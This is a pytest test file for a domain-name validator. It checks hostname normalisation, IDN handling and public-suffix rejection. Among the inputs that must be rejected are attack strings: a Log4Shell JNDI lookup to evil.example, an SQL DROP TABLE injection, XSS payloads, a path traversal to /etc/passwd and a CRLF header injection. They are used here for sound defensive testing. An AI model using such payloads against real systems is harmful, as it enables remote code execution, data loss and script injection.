"""Input validation of domains crossing the API trust boundary (spec section 6.2)."""

from __future__ import annotations

import pytest

from app.validation import InvalidDomain, ValidatedDomain, normalize_hostname, validate_domain


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("example.com", "example.com"),
        ("GOOGLE.COM", "google.com"),
        ("www.Google.com.", "www.google.com"),
        ("  cathaybk.com.tw  ", "cathaybk.com.tw"),
        ("Bücher.de", "xn--bcher-kva.de"),
        ("faß.de", "xn--fa-hia.de"),  # non-transitional UTS #46
        ("台灣.tw", "xn--kpry57d.tw"),
        ("國泰世華.台灣", "xn--rhq21tp4s36u.xn--kpry57d"),
        ("example\u3002com", "example.com"),  # ideographic full stop
        ("ＥＸＡＭＰＬＥ．ＣＯＭ", "example.com"),  # full-width forms
        ("xn--kpry57d.tw", "xn--kpry57d.tw"),
        ("XN--BCHER-KVA.DE", "xn--bcher-kva.de"),
        ("xn--i-7iq.ws", "xn--i-7iq.ws"),  # emoji IDN as browsers produce it
        ("a-b.c-d.shop", "a-b.c-d.shop"),
        ("0xdappplus.com", "0xdappplus.com"),
        ("123.example.com", "123.example.com"),
        ("a" * 63 + ".com", "a" * 63 + ".com"),
    ],
)
def test_accepts_and_normalizes(raw: str, expected: str) -> None:
    assert normalize_hostname(raw) == expected


LONG_NAME = ".".join(["a" * 60] * 5) + ".com"  # 309 characters


@pytest.mark.parametrize(
    "raw",
    [
        "",
        "   ",
        "com",
        "localhost",
        "https://example.com",
        "http://example.com/",
        "example.com/path",
        "example.com?q=1",
        "example.com#frag",
        "example.com:8080",
        "user@example.com",
        "user:pass@example.com",
        "exa mple.com",
        "example.com\r\nX-Injected: 1",
        "example.com\n",
        "\texample.com",
        "example.com\x00",
        "exam\u200bple.com",  # zero-width space would be silently dropped by IDNA
        "\u202eexample.com",  # bidi override
        "example..com",
        ".example.com",
        "example.com..",
        "-example.com",
        "example-.com",
        "exa_mple.com",
        "a" * 64 + ".com",
        LONG_NAME,
        "x" * 600,
        "127.0.0.1",
        "8.8.8.8",
        "1.2.3.4.5",
        "0x7f.1",
        "[::1]",
        "::1",
        "2001:db8::1",
        "my.localhost",
        "printer.local",
        "corp.internal",
        "site.test",
        "foo.example",
        "foo.invalid",
        "1.0.0.127.in-addr.arpa",
        "duckduckgogg42xjoc72x3sjasowoarfbgcmvfimaftt6twagswzczad.onion",
        "xn--zz.com",  # invalid punycode
        "xn--abc.com",  # decodes to ASCII only
        "<script>alert(1)</script>.com",
        "example.com'; DROP TABLE domains;--",
        "${jndi:ldap://evil.example/a}",
        "../../etc/passwd",
        "%2e%2e%2fexample.com",
        "example.com\\evil",
        '"example.com"',
    ],
)
def test_rejects(raw: str) -> None:
    with pytest.raises(InvalidDomain):
        normalize_hostname(raw)


@pytest.mark.parametrize("raw", [None, 42, 1.5, ["example.com"], {"d": 1}, b"example.com"])
def test_rejects_non_strings(raw: object) -> None:
    with pytest.raises(InvalidDomain):
        normalize_hostname(raw)


def test_error_message_does_not_echo_input() -> None:
    with pytest.raises(InvalidDomain) as info:
        normalize_hostname("<img src=x onerror=alert(1)>.com")
    assert str(info.value) == "invalid domain"


def test_normalized_output_alphabet() -> None:
    for raw in ["Bücher.de", "國泰世華.台灣", "WWW.EXAMPLE.COM."]:
        host = normalize_hostname(raw)
        assert set(host) <= set("abcdefghijklmnopqrstuvwxyz0123456789.-")


@pytest.mark.parametrize(
    ("raw", "hostname", "registrable"),
    [
        ("www.google.com", "www.google.com", "google.com"),
        ("login.cathaybk.com.tw", "login.cathaybk.com.tw", "cathaybk.com.tw"),
        ("stock7838.netlify.app", "stock7838.netlify.app", "stock7838.netlify.app"),
        ("a.b.someone.github.io", "a.b.someone.github.io", "someone.github.io"),
        ("www.國泰世華.台灣", "www.xn--rhq21tp4s36u.xn--kpry57d", "xn--rhq21tp4s36u.xn--kpry57d"),
    ],
)
def test_validate_domain_reduces_to_registrable(psl, raw, hostname, registrable) -> None:
    assert validate_domain(raw, psl) == ValidatedDomain(hostname, registrable)


@pytest.mark.parametrize("raw", ["com.tw", "github.io", "co.uk", "gov.tw", "netlify.app"])
def test_validate_domain_rejects_public_suffixes(psl, raw: str) -> None:
    with pytest.raises(InvalidDomain):
        validate_domain(raw, psl)
